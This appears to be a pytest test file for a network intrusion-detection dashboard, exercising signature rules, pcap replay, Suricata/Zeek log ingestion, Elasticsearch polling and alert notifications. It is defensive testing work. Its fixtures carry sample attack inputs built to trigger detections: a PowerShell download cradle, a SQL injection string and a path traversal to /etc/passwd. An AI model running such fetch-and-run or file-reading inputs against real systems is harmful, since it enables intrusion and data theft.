import asyncio, json, os, time
import httpx, pytest
from conftest import by_name, feed
import fixtures as X
from app import frames as F
from app.detect.rules import RuleEngine
from app.hub import Hub, SourceError
from app.config import Settings
from app.store import Store
from app.sources.elastic import ElasticsearchSource, map_es_hit
from app.sources.pcap import PcapReplay, ingest_pcap
from app.sources.securityonion import JsonTailer, SecurityOnionSource, map_eve, map_zeek


def test_yaml_signature_fires_and_toggles(hub):
    pkt = F.tcp("10.0.0.23", "10.0.0.31", 40020, 8080, "PA", b"POST /x\r\n\r\npowershell -c (New-Object Net.WebClient).DownloadString('http://x')")
    feed(hub, [(X.T0, pkt)])
    a = by_name(hub, "PowerShell download cradle")
    assert a and a[0]["mitre"] == "T1059" and hub.rules.hits[9000011] == 1
    assert hub.rules.set_enabled(9000011, False)
    hub.alerts.clear(); hub.alert_index.clear()
    feed(hub, [(X.T0 + 1000, pkt)])
    assert not by_name(hub, "PowerShell")


def test_rule_hot_reload_and_import(tmp_path, hub):
    p = tmp_path / "r.yml"
    p.write_text("- {id: 1, name: T1, severity: low, proto: tcp, content: ['zzz']}\n")
    e = RuleEngine(p)
    assert len(e.rules) == 1
    time.sleep(0.01); p.write_text("- {id: 1, name: T1, severity: low, proto: tcp, content: ['zzz']}\n- {id: 2, name: T2, content: ['yyy']}\n")
    os.utime(p, (time.time() + 5, time.time() + 5))
    e.maybe_reload()
    assert len(e.rules) == 2
    res = e.add_imported('alert tcp any any -> any 80 (msg:"X"; content:"abc"; sid:77; rev:1;)\nalert tcp any any -> any any (msg:"Y"; byte_test:1,>,2,0; sid:78;)')
    assert res["added"] == 1 and len(e.rules) == 3


def test_pcap_replay_end_to_end(hub, tmp_path):
    """Replay a capture holding a scan, brute force, DNS tunnelling and web attacks; check alerts, flows and analytics."""
    fr = X.port_scan() + X.brute(22) + X.dns_tunnel() + X.web("/i.php?id=1' UNION SELECT NULL--") + X.web("/d?f=../../../etc/passwd", t=X.T0 + 2)
    path = tmp_path / "attack.pcap"
    path.write_bytes(F.pcap_bytes(sorted(fr, key=lambda x: x[0])))
    n = ingest_pcap(hub, path)
    assert n == len(fr)
    got = {(a["name"], a["mitre"]) for a in hub.alerts.values()}
    for needle in (("SYN port scan", "T1046"), ("SSH brute force", "T1110"), ("DNS tunnelling / DGA-like queries", "T1071.004"),
                   ("SQL injection attempt", "T1190"), ("Path traversal / LFI", "T1190")):
        assert needle in got, needle
    assert hub.flows and hub.hosts and hub.proto_bytes["TCP"] > 0
    from app import views
    assert views.analytics(hub)["attack_types"] and views.overview(hub)["total_packets"] == n


async def test_pcap_replay_source_is_paced(hub, tmp_path):
    path = tmp_path / "a.pcap"
    path.write_bytes(F.pcap_bytes([(X.T0 + i * 0.1, F.icmp("10.0.0.5", "10.0.0.1")) for i in range(10)]))
    s = PcapReplay(path, speed=10)
    t = asyncio.create_task(s.run(hub)); await asyncio.sleep(0.6); t.cancel()
    assert s.done and hub.total_packets == 10


def test_tailer_handles_rotation_truncation_partial_lines(tmp_path):
    f = tmp_path / "eve.json"
    f.write_text('{"a":1}\n')
    t = JsonTailer(str(tmp_path / "eve*.json"))
    assert t.poll() == []                                          # existing history is skipped on first poll
    with open(f, "a") as fh:
        fh.write('{"a":2}\n{"a":3')
    assert t.poll() == [{"a": 2}]                                  # partial line waits for its newline
    with open(f, "a") as fh:
        fh.write('}\n')
    assert t.poll() == [{"a": 3}]
    f.write_text('{"a":9}\n')                                       # truncated
    assert t.poll() == [{"a": 9}]
    f.rename(tmp_path / "eve-1.json"); (tmp_path / "eve.json").write_text('{"a":10}\n')   # rotated: new file read from start
    assert {"a": 10} in t.poll()


def test_tailer_reports_unreadable_file(tmp_path, monkeypatch):
    f = tmp_path / "eve.json"; f.write_text("{}\n")
    t = JsonTailer(str(f), from_start=True)
    real = open
    monkeypatch.setattr("builtins.open", lambda *a, **k: (_ for _ in ()).throw(PermissionError()) if str(a[0]) == str(f) else real(*a, **k))
    t.poll()
    assert t.errors and "permission denied" in t.errors[0]


def test_map_eve_alert_flow_and_zeek():
    a = map_eve({"timestamp": "2026-12-06T10:00:00.123456+0000", "event_type": "alert", "src_ip": "1.2.3.4", "dest_ip": "10.0.0.5",
                 "dest_port": 22, "community_id": "1:abc", "alert": {"signature": "ET SCAN Potential SSH Scan", "signature_id": 2001219,
                 "severity": 2, "category": "Attempted Information Leak", "metadata": {"mitre_technique_id": ["T1046"]}}})
    assert a.severity == "med" and a.mitre == "T1046" and a.source == "Suricata" and a.community_id == "1:abc"
    f = map_eve({"timestamp": "2026-12-06T10:00:00.1+0000", "event_type": "flow", "src_ip": "10.0.0.5", "dest_ip": "1.1.1.1", "src_port": 5555,
                 "dest_port": 443, "proto": "TCP", "app_proto": "tls", "flow": {"pkts_toserver": 3, "pkts_toclient": 4, "bytes_toserver": 300, "bytes_toclient": 900}})
    assert f.packets == 7 and f.bytes == 1200 and f.id.startswith("1:")
    z = map_zeek("conn", {"ts": 1.7e9, "id.orig_h": "10.0.0.5", "id.orig_p": 5555, "id.resp_h": "1.1.1.1", "id.resp_p": 443, "proto": "tcp",
                          "service": "ssl", "orig_pkts": 3, "resp_pkts": 4, "orig_ip_bytes": 300, "resp_ip_bytes": 900})
    assert z.id == f.id                                            # Community ID correlates Suricata and Zeek records
    assert map_zeek("notice", {"ts": 1.7e9, "note": "Scan::Port_Scan", "src": "1.2.3.4"}).source == "Zeek"


async def test_security_onion_source_end_to_end(hub, tmp_path):
    eve, zeek = tmp_path / "suri", tmp_path / "zeek"
    eve.mkdir(); zeek.mkdir()
    (eve / "eve.json").write_text("")
    s = SecurityOnionSource(str(eve / "eve*.json"), str(zeek))
    task = asyncio.create_task(s.run(hub)); await asyncio.sleep(0.7)
    with open(eve / "eve.json", "a") as fh:
        fh.write(json.dumps({"timestamp": "2026-12-06T10:00:00.1+0000", "event_type": "alert", "src_ip": "185.220.101.4", "dest_ip": "10.0.0.5",
                             "alert": {"signature": "ET SCAN Nmap", "signature_id": 1, "severity": 1}}) + "\n")
    with open(zeek / "conn.log", "a") as fh:
        fh.write(json.dumps({"ts": time.time(), "id.orig_h": "10.0.0.5", "id.orig_p": 1, "id.resp_h": "8.8.8.8", "id.resp_p": 53, "proto": "udp"}) + "\n")
    await asyncio.sleep(1.2); task.cancel()
    a = by_name(hub, "ET SCAN Nmap")
    assert a and a[0]["source"] == "Suricata" and a[0]["severity"] == "crit"      # high x critical asset 10.0.0.5
    assert any(f.dst == "8.8.8.8" for f in hub.flows.values())
    assert s.status()["events"]["eve"] == 1


async def test_security_onion_missing_raises_for_fallback(hub, tmp_path):
    with pytest.raises(SourceError):
        await SecurityOnionSource(str(tmp_path / "nope/eve*.json"), str(tmp_path / "nozeek")).run(hub)


async def test_unavailable_source_falls_back_to_demo(hub):
    from app.sources.live import LiveInterfaceSource
    await hub.start()
    await hub.set_source(LiveInterfaceSource("nonexistent0"))
    await asyncio.sleep(3)
    assert hub.warning and "Falling back" in hub.warning and hub.source.kind == "demo"
    await hub.stop()


def test_elastic_mapping_and_source():
    a = map_es_hit({"@timestamp": "2026-12-06T10:00:00Z", "rule": {"name": "ET TEST"}, "source": {"ip": "1.2.3.4"}, "destination": {"ip": "10.0.0.5"},
                    "event": {"severity": 1}, "network": {"community_id": "1:x"}})
    assert a.name == "ET TEST" and a.severity == "high" and a.community_id == "1:x"
    assert map_es_hit({"message": "no rule"}) is None


async def test_elastic_source_polls(hub):
    def handler(req):
        return httpx.Response(200, json={"hits": {"hits": [{"_source": {"@timestamp": "2026-12-06T10:00:00Z", "rule.name": "ET E", "source.ip": "9.9.9.9", "destination.ip": "10.0.0.5"}}]}})
    s = ElasticsearchSource("http://es:9200", transport=httpx.MockTransport(handler))
    t = asyncio.create_task(s.run(hub)); await asyncio.sleep(0.3); t.cancel()
    assert by_name(hub, "ET E")


async def test_notifications_post_to_webhook_slack_telegram():
    from app.notify import send
    seen = []
    tr = httpx.MockTransport(lambda r: (seen.append(str(r.url)), httpx.Response(200))[1])
    s = Settings(webhook_url="http://hook/x", slack_url="http://slack/y", telegram_token="T", telegram_chat="1")
    a = dict(id="LW-1", severity="crit", name="x", src="1.1.1.1", dst="10.0.0.5", mitre="T1", score=90)
    assert await send(s, a, tr) == 3 and len(seen) == 3
    assert await send(Settings(), a, tr) == 0                       # nothing configured, nothing sent
